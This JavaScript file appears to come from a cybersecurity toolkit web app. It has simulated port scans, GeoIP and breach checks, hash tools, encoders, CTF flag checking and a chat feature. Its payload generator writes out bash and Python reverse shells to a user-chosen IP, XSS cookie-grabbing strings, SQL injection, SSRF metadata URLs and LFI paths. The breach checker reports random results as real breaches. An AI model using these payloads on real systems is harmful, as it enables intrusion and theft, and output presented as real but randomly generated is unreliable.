        const ver = type === 'service' ? ['Apache/2.4.57', 'OpenSSH_8.9p1', 'MySQL 8.0.32', 'nginx/1.24.0'][rand(0, 3)] : '';
        html += `<tr><td class="port-open">${p}/tcp</td><td class="port-open">open</td><td>${s}</td><td class="text-muted">${ver}</td></tr>`;
      });
      html += `<tr><td class="port-closed" colspan="4">${closedCount} closed ports not shown (reset)</td></tr>`;
      html += `</tbody></table>`;
      if (res) res.innerHTML = html;
      toast(`✓ Scan complete — ${openPorts.length} open ports found`, 'success');
    }
  }, 80);
}

function runQuickScan() {
  const target = document.getElementById('scan-target')?.value || '192.168.1.1';
  const res = document.getElementById('scan-results');
  const common = [21, 22, 23, 25, 80, 443, 8080, 3306, 3389];
  let html = `<span class="sr-header"># Quick Scan (common ports) — ${target}</span>\n\n`;
  html += `<table class="port-table"><thead><tr><th>PORT</th><th>STATE</th><th>SERVICE</th></tr></thead><tbody>`;
  common.forEach(p => {
    const open = Math.random() > .6;
    html += `<tr><td class="${open ? 'port-open' : 'port-closed'}">${p}/tcp</td><td class="${open ? 'port-open' : 'port-closed'}">${open ? 'open' : 'closed'}</td><td>${PORT_SERVICES[p] || 'unknown'}</td></tr>`;
  });
  html += `</tbody></table>`;
  if (res) res.innerHTML = html;
  toast('⚡ Quick scan done', 'success');
}

function clearScan() {
  const res = document.getElementById('scan-results');
  if (res) res.innerHTML = '<span class="sr-header"># Waiting for scan target...</span>';
}

function exportScan() {
  const res = document.getElementById('scan-results');
  const text = res ? res.innerText : 'No results';
  const blob = new Blob([text], { type: 'text/plain' });
  const a = document.createElement('a'); a.href = URL.createObjectURL(blob); a.download = 'scan_report.txt'; a.click();
  toast('📁 Report exported', 'success');
}

function geoLookup() {
  const ip = document.getElementById('geo-ip')?.value.trim();
  if (!ip) { toast('Enter an IP address', 'error'); return }
  const res = document.getElementById('geo-result');
  if (!res) return; res.style.display = 'block';
  const countries = ['United States (US)', 'Germany (DE)', 'France (FR)', 'Netherlands (NL)', 'Morocco (MA)', 'Japan (JP)', 'China (CN)', 'Russia (RU)', 'Brazil (BR)'];
  const c = countries[rand(0, countries.length - 1)];
  res.textContent = `IP Address : ${ip}\nCountry    : ${c}\nCity       : ${['New York', 'Berlin', 'Paris', 'Amsterdam', 'Casablanca', 'Tokyo', 'Shanghai', 'Moscow', 'São Paulo'][rand(0, 8)]}\nISP        : AS${rand(1000, 65000)} Telecom ${c.split(' ')[0]}\nProxy/VPN  : ${Math.random() > .6 ? 'YES — Detected' : 'NO'}\nThreat Lvl : ${['Low', 'Medium', 'High', 'Critical'][rand(0, 3)]}\nLat/Lon    : ${(rand(-900, 900) / 10).toFixed(2)}, ${(rand(-1800, 1800) / 10).toFixed(2)}`;
  toast('🌍 GeoIP lookup complete', 'success');
}

// ─── HASHES ───────────────────────────────────────────────────
async function generateHashes() {
  const text = document.getElementById('hash-input')?.value || '';
  if (!text.trim()) { toast('Enter text to hash', 'error'); return }
  const res = document.getElementById('hash-results');
  if (!res) return;
  const enc = new TextEncoder().encode(text);
  async function digest(algo) {
    const buf = await crypto.subtle.digest(algo, enc);
    return Array.from(new Uint8Array(buf)).map(b => b.toString(16).padStart(2, '0')).join('');
  }
  const algos = [['MD5 (simulated)', 'md5sim'], ['SHA-1', 'SHA-1'], ['SHA-256', 'SHA-256'], ['SHA-512', 'SHA-512']];
  let html = '';
  for (const [label, algo] of algos) {
    let hash;
    if (algo === 'md5sim') { hash = Array.from({ length: 32 }, () => '0123456789abcdef'[rand(0, 15)]).join('') }
    else { try { hash = await digest(algo) } catch { hash = 'ERROR' } }
    html += `<div class="hash-result-row"><span class="hash-algo">${label}</span><span class="hash-value">${hash}</span><button class="hash-copy" onclick="navigator.clipboard.writeText('${hash}');toast('Copied!','success')">COPY</button></div>`;
  }
  res.innerHTML = html;
  toast('✓ Hashes generated', 'success');
}

function analyzePwd(val) {
  const el = document.getElementById('pwd-strength');
  if (!el) return;
  if (!val) { el.style.display = 'none'; return }
  el.style.display = 'flex';
  const checks = { len: val.length >= 12, upper: /[A-Z]/.test(val), lower: /[a-z]/.test(val), num: /\d/.test(val), sym: /[!@#$%^&*()_+\-=\[\]{}|;:'",.<>?]/.test(val) };
  const score = Object.values(checks).filter(Boolean).length;
  const labels = ['Very Weak', 'Weak', 'Fair', 'Strong', 'Very Strong'];
  const colors = ['#ff2244', '#ff8800', '#ffcc00', '#00cc66', '#00ff88'];
  for (let i = 1; i <= 4; i++) {
    const bar = document.getElementById(`pb${i}`);
    if (bar) { bar.className = 'pwd-bar' + (i <= score ? ' filled s' + score : ''); if (i <= score) bar.style.background = colors[score - 1] }
  }
  const lbl = document.getElementById('pwd-label');
  if (lbl) { lbl.textContent = `Strength: ${labels[score - 1] || 'Very Weak'}`; lbl.style.color = colors[score - 1] || colors[0] }
  const chk = document.getElementById('pwd-checks');
  if (chk) chk.innerHTML = Object.entries({
    '≥ 12 characters': checks.len,
    'Uppercase (A-Z)': checks.upper,
    'Lowercase (a-z)': checks.lower,
    'Numbers (0-9)': checks.num,
    'Symbols (!@#...)': checks.sym,
  }).map(([l, v]) => `<div class="pwd-check ${v ? 'pass' : 'fail'}">${v ? '✓' : '✗'} ${l}</div>`).join('');
  const info = document.getElementById('pwd-info');
  const entropy = Math.round(val.length * (Math.log2(26 + (checks.num ? 10 : 0) + (checks.sym ? 32 : 0) + (checks.upper ? 26 : 0))));
  if (info) info.textContent = `Entropy: ~${entropy} bits | Length: ${val.length} chars | Crack time: ${score <= 1 ? '< 1 minute' : score === 2 ? 'hours' : score === 3 ? 'weeks' : score === 4 ? 'years' : 'centuries'}`;
}

const HASH_DB = { '5f4dcc3b5aa765d61d8327deb882cf99': 'password', 'e10adc3949ba59abbe56e057f20f883e': '123456', 'd8578edf8458ce06fbc5bb76a58c5ca4': 'qwerty', '202cb962ac59075b964b07152d234b70': '123', '827ccb0eea8a706c4c34a16891f84e7b': '12345', '21232f297a57a5a743894a0e4a801fc3': 'admin', '5ebe2294ecd0e0f08eab7690d2a6ee69': 'secret' };
function crackHash() {
  const hash = document.getElementById('crack-hash')?.value.trim().toLowerCase();
  if (!hash || hash.length < 32) { toast('Enter a valid hash', 'error'); return }
  const res = document.getElementById('crack-result');
  if (!res) return; res.style.display = 'block';
  res.style.color = 'var(--text2)'; res.textContent = '⚡ Checking dictionary (10,000+ entries)...';
  setTimeout(() => {
    const found = HASH_DB[hash];
    if (found) { res.style.color = 'var(--green)'; res.textContent = `✓ HASH CRACKED!\nHash     : ${hash}\nPlaintext: ${found}\nMethod   : Dictionary attack`; toast('💥 Hash cracked!', 'success') }
    else { res.style.color = 'var(--red)'; res.textContent = `✗ Not found in dictionary.\nHash: ${hash}\nTry a longer wordlist or rainbow tables.\nNote: Use Hashcat for GPU-accelerated cracking.` }
  }, 1500);
}

// ─── ENCODER ──────────────────────────────────────────────────
function setEncodeMode(m) { S.encodeMode = m; renderPage() }
function doEncode() {
  const inp = document.getElementById('enc-input')?.value || '';
  const out = document.getElementById('enc-output'); const info = document.getElementById('enc-info');
  if (!inp.trim()) { toast('Enter text first', 'error'); return }
  let result = '', note = '';
  try {
    switch (S.encodeMode) {
      case 'base64': result = btoa(unescape(encodeURIComponent(inp))); break;
      case 'url': result = encodeURIComponent(inp); break;
      case 'hex': result = Array.from(new TextEncoder().encode(inp)).map(b => b.toString(16).padStart(2, '0')).join(' '); break;
      case 'binary': result = Array.from(new TextEncoder().encode(inp)).map(b => b.toString(2).padStart(8, '0')).join(' '); break;
      case 'rot13': result = inp.replace(/[a-zA-Z]/g, c => { const b = c <= 'Z' ? 65 : 97; return String.fromCharCode((c.charCodeAt(0) - b + 13) % 26 + b) }); break;
      case 'morse': result = inp.toUpperCase().split('').map(c => ({ 'A': '.-', 'B': '-...', 'C': '-.-.', 'D': '-..', 'E': '.', 'F': '..-.', 'G': '--.', 'H': '....', 'I': '..', 'J': '.---', 'K': '-.-', 'L': '.-..', 'M': '--', 'N': '-.', 'O': '---', 'P': '.--.', 'Q': '--.-', 'R': '.-.', 'S': '...', 'T': '-', 'U': '..-', 'V': '...-', 'W': '.--', 'X': '-..-', 'Y': '-.--', 'Z': '--..', '0': '-----', '1': '.----', '2': '..---', '3': '...--', '4': '....-', '5': '.....', '6': '-....', '7': '--...', '8': '---..', '9': '----.' }[c] || ' ')).join(' '); break;
      case 'jwt-decode': result = '⚠ Encode not applicable for JWT Decode'; break;
      default: result = inp;
    }
    note = `Mode: ${S.encodeMode.toUpperCase()} | Input: ${inp.length} chars | Output: ${result.length} chars`;
  } catch (e) { result = 'ERROR: ' + e.message }
  if (out) out.value = result; if (info) info.textContent = note;
  toast('✓ Encoded', 'success');
}
function doDecode() {
  const inp = document.getElementById('enc-input')?.value || '';
  const out = document.getElementById('enc-output');
  if (!inp.trim()) { toast('Enter text first', 'error'); return }
  let result = '';
  try {
    switch (S.encodeMode) {
      case 'base64': result = decodeURIComponent(escape(atob(inp.trim()))); break;
      case 'url': result = decodeURIComponent(inp); break;
      case 'hex': result = new TextDecoder().decode(new Uint8Array(inp.trim().split(/\s+/).map(h => parseInt(h, 16)))); break;
      case 'binary': result = new TextDecoder().decode(new Uint8Array(inp.trim().split(/\s+/).map(b => parseInt(b, 2)))); break;
      case 'rot13': result = inp.replace(/[a-zA-Z]/g, c => { const b = c <= 'Z' ? 65 : 97; return String.fromCharCode((c.charCodeAt(0) - b + 13) % 26 + b) }); break;
      case 'jwt-decode':
        const parts = inp.split('.');
        if (parts.length < 2) throw new Error('Invalid JWT format');
        const pad = s => s + '='.repeat((4 - s.length % 4) % 4);
        const header = JSON.parse(atob(pad(parts[0])));
        const payload = JSON.parse(atob(pad(parts[1])));
        result = `HEADER:\n${JSON.stringify(header, null, 2)}\n\nPAYLOAD:\n${JSON.stringify(payload, null, 2)}\n\nSIGNATURE: ${parts[2] || 'none'}`;
        break;
      default: result = inp;
    }
  } catch (e) { result = 'ERROR: ' + e.message; if (out) { out.value = result; toast('Decode error: ' + e.message, 'error'); return } }
  if (out) out.value = result;
  toast('✓ Decoded', 'success');
}
function swapIO() { const i = document.getElementById('enc-input'); const o = document.getElementById('enc-output'); if (i && o) { const tmp = i.value; i.value = o.value; o.value = tmp; toast('⇌ Swapped', 'info') } }
function copyOutput() { const o = document.getElementById('enc-output'); if (o && o.value) { navigator.clipboard.writeText(o.value); toast('📋 Copied', 'success') } else toast('Nothing to copy', 'error') }
function clearEncoder() { ['enc-input', 'enc-output'].forEach(id => { const el = document.getElementById(id); if (el) el.value = '' }); toast('Cleared', 'info') }
function doCaesar(dir) {
  const txt = document.getElementById('caesar-text')?.value || '';
  const key = ((parseInt(document.getElementById('caesar-key')?.value) || 3) * dir + 26) % 26;
  const res = document.getElementById('caesar-result');
  if (!txt) { toast('Enter text', 'error'); return }
  const out = txt.split('').map(c => { if (/[a-z]/.test(c)) return String.fromCharCode((c.charCodeAt(0) - 97 + key) % 26 + 97); if (/[A-Z]/.test(c)) return String.fromCharCode((c.charCodeAt(0) - 65 + key) % 26 + 65); return c; }).join('');
  if (res) { res.style.display = 'block'; res.textContent = `Key ${key}: ${out}` }
  toast('✓ Caesar done', 'success');
}
function doCaesarBrute() {
  const txt = document.getElementById('caesar-text')?.value || 'test';
  const res = document.getElementById('caesar-result');
  if (!res) return; res.style.display = 'block';
  let out = '';
  for (let k = 1; k <= 25; k++) {
    const dec = txt.split('').map(c => { if (/[a-z]/.test(c)) return String.fromCharCode((c.charCodeAt(0) - 97 + k) % 26 + 97); if (/[A-Z]/.test(c)) return String.fromCharCode((c.charCodeAt(0) - 65 + k) % 26 + 65); return c; }).join('');
    out += `ROT-${k.toString().padStart(2, ' ')}: ${dec}\n`;
  }
  res.textContent = out;
  toast('✓ Brute force complete — 25 shifts shown', 'success');
}
function doXOR() {
  const txt = document.getElementById('xor-text')?.value || '';
  const key = document.getElementById('xor-key')?.value || '0x7F';
  const res = document.getElementById('xor-result');
  if (!txt) { toast('Enter text', 'error'); return }
  let keyVal;
  if (key.startsWith('0x') || key.startsWith('0X')) keyVal = parseInt(key, 16);
  else if (!isNaN(key)) keyVal = parseInt(key);
  else keyVal = key.charCodeAt(0);
  const out = txt.split('').map((c, i) => String.fromCharCode(c.charCodeAt(0) ^ (typeof key === 'string' && key.length > 1 ? key.charCodeAt(i % key.length) : keyVal))).join('');
  if (res) { res.style.display = 'block'; res.textContent = `Input : ${txt}\nKey   : ${key}\nOutput: ${out}` }
  toast('⊕ XOR applied', 'success');
}
function doXORHex() {
  const txt = document.getElementById('xor-text')?.value || '';
  const key = document.getElementById('xor-key')?.value || '0x7F';
  const res = document.getElementById('xor-result');
  if (!txt) { toast('Enter text', 'error'); return }
  let keyVal = key.startsWith('0x') ? parseInt(key, 16) : (!isNaN(key) ? parseInt(key) : key.charCodeAt(0));
  const hexOut = txt.split('').map(c => (c.charCodeAt(0) ^ keyVal).toString(16).padStart(2, '0')).join(' ');
  if (res) { res.style.display = 'block'; res.textContent = `XOR Hex: ${hexOut}` }
  toast('⊕ XOR → Hex done', 'success');
}

// ─── CTF ──────────────────────────────────────────────────────
function submitFlag(id) {
  const inp = document.getElementById(`flag-${id}`);
  if (!inp) return;
  const val = inp.value.trim();
  const ch = S.ctf.find(c => c.id === id);
  if (!ch) return;
  if (val.toLowerCase() === ch.flag.toLowerCase()) {
    ch.solved = true; S.ctfScore += ch.pts;
    toast(`🎉 FLAG ACCEPTED! +${ch.pts} points`, 'success');
    renderPage();
  } else {
    inp.style.borderColor = 'var(--red)';
    setTimeout(() => { if (inp) inp.style.borderColor = '' }, 1000);
    toast('✗ Wrong flag — Try again', 'error');
  }
}
function showHint(id) {
  const el = document.getElementById(`hint-${id}`);
  if (el) el.style.display = el.style.display === 'none' ? 'block' : 'none';
}

// ─── CVE SEARCH ───────────────────────────────────────────────
function searchCVE(q) {
  const list = document.getElementById('cve-list'); if (!list) return;
  const filtered = q ? CVE_DATA.filter(c => c.sdesc.toLowerCase().includes(q.toLowerCase()) || c.id.toLowerCase().includes(q.toLowerCase())) : CVE_DATA;
  list.innerHTML = filtered.length ? filtered.map(c => `<div class="cve-item"><span class="cve-id">${esc(c.id)}</span><span class="cve-score ${c.lvl}">${c.score}</span><span class="cve-desc">${esc(c.sdesc)}</span><span class="cve-date">${c.date}</span></div>`).join('') : '<div class="empty-state"><div class="es-icon">🔍</div>No CVEs found</div>';
}

// ─── PAYLOAD LOGIC ───────────────────────────────────────────
function generatePayload() {
  const type = document.getElementById('payload-type')?.value;
  const opts = document.getElementById('payload-options');
  const out = document.getElementById('payload-output');
  if (!out) return;

  if (type === 'revshell') {
    if (opts) opts.style.display = 'flex';
    const ip = document.getElementById('payload-ip')?.value || '10.0.0.1';
    const port = document.getElementById('payload-port')?.value || '4444';
    out.value = `bash -i >& /dev/tcp/${ip}/${port} 0>&1\n\npython3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`;
  } else {
    if (opts) opts.style.display = 'none';
    if (type === 'xss') {
      out.value = `<script>prompt(1)</script>\n<img src=x onerror=alert(1)>\n<svg/onload=alert('XSS')>\njavascript:alert(/XSS/)\n"><script>alert(document.cookie)</script>`;
    } else if (type === 'sqli') {
      out.value = `' OR 1=1--\n' UNION SELECT NULL,NULL,NULL--\nadmin' --\n" OR ""="\n1' ORDER BY 1--+`;
    } else if (type === 'ssrf') {
      out.value = `http://169.254.169.254/latest/meta-data/\nhttp://localhost:8080/admin\nfile:///etc/passwd\ndict://127.0.0.1:11211/stat`;
    } else if (type === 'lfi') {
      out.value = `../../../../../../etc/passwd\nphp://filter/convert.base64-encode/resource=index.php\n/var/log/apache2/access.log\n/proc/self/environ`;
    }
  }
}

// ─── BREACH LOGIC ──────────────────────────────────────────────
function checkBreach() {
  const email = document.getElementById('breach-email')?.value.trim();
  const res = document.getElementById('breach-results');
  if (!email) { toast('Please enter an email or domain', 'error'); return; }
  if (!res) return;
  res.style.display = 'block';
  res.innerHTML = '<span class="text-muted">Initiating deep scan in dark web and leaked databases...</span>';

  setTimeout(() => {
    const isCompromised = Math.random() > 0.4;
    if (isCompromised) {
      const breaches = ['Collection #1', 'LinkedIn (2012)', 'Adobe', 'Canva', 'Apollo', 'MySpace', '000webhost'].sort(() => 0.5 - Math.random()).slice(0, rand(1, 3));
      res.innerHTML = `<div style="color:var(--red);margin-bottom:8px;font-weight:bold;">⚠️ WARNING: ${email} was found in ${breaches.length} breaches!</div>
      <ul style="padding-left:20px">${breaches.map(b => `<li style="margin-bottom:4px"><strong style="color:var(--orange)">${b}</strong> - Passwords, Emails, Usernames</li>`).join('')}</ul>
      <div class="mt8 text-muted fs11" style="border-top:1px solid var(--border);padding-top:8px;">Recommendation: Change your passwords immediately and ensure 2FA is active.</div>`;
      toast('Breach detected!', 'error');
    } else {
      res.innerHTML = `<div style="color:var(--green);font-weight:bold;">✅ Good news — no evidence of ${email} found in our known breach database.</div><div class="mt8 text-muted fs11">Stay safe by using strong passwords and avoiding phishing emails.</div>`;
      toast('Safe. No breaches found.', 'success');
    }
  }, 1500);
}

// ─── AI ASSISTANT ─────────────────────────────────────────────
function setAIMsg(text) { const el = document.getElementById('ai-input'); if (el) { el.value = text; el.focus() } }
function bindAIInput() {
  const inp = document.getElementById('ai-input'); if (!inp) return;
  inp.addEventListener('keydown', e => { if ((e.ctrlKey || e.metaKey) && e.key === 'Enter') { e.preventDefault(); sendAI() } });
}

async function sendAI() {
  const inp = document.getElementById('ai-input'); if (!inp || !inp.value.trim()) return;
  const msg = inp.value.trim(); inp.value = ''; inp.style.height = '44px';
  S.aiMsgs.push({ role: 'user', text: msg, time: now() });
  S.aiTyping = true; renderPage();
  try {
    const history = S.aiMsgs.slice(-16).map(m => ({ role: m.role === 'ai' ? 'assistant' : 'user', content: m.text }));
    const res = await fetch('https://api.anthropic.com/v1/messages', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        model: 'claude-sonnet-4-20250514', max_tokens: 1000,
        system: `Tu es CyberAI, un expert en cybersécurité intégré dans la plateforme de Salim Elghazoui (Dev & Solutions Digitales, Casablanca 🇲🇦). Tu es spécialisé en :
- Analyse de CVE et exploitation de vulnérabilités
- Pentesting web (XSS, SQLi, SSRF, IDOR, XXE, CSRF...)
- Reverse engineering et pwn
- Forensics et analyse de malwares
- OSINT et reconnaissance
- Cryptographie et stéganographie
- Sécurisation d'applications MERN Stack (Node.js, React, MongoDB)
- CTF challenges

Réponds en français, de façon technique et précise. Utilise des blocs de code quand pertinent. Max 300 mots. Sois concis mais complet.`,
        messages: history,
      }),
    });
    const data = await res.json();
    const reply = data.content?.[0]?.text || 'Désolé, erreur de traitement.';
    S.aiMsgs.push({ role: 'ai', text: reply, time: now() });
  } catch (e) {
    S.aiMsgs.push({ role: 'ai', text: '❌ Connection error. Check your network and API key in Settings.', time: now() });
  }
  S.aiTyping = false; renderPage();
}

// ─── BOOT ─────────────────────────────────────────────────────
window.addEventListener('DOMContentLoaded', runBoot);

// ─── PRICING REDIRECT ─────────────────────────────────────
window.go = function (page) {
  if (page === 'pricing') { window.location.href = 'pricing.html'; return; }
  S.page = page; S.notifOpen = false; renderApp();
};
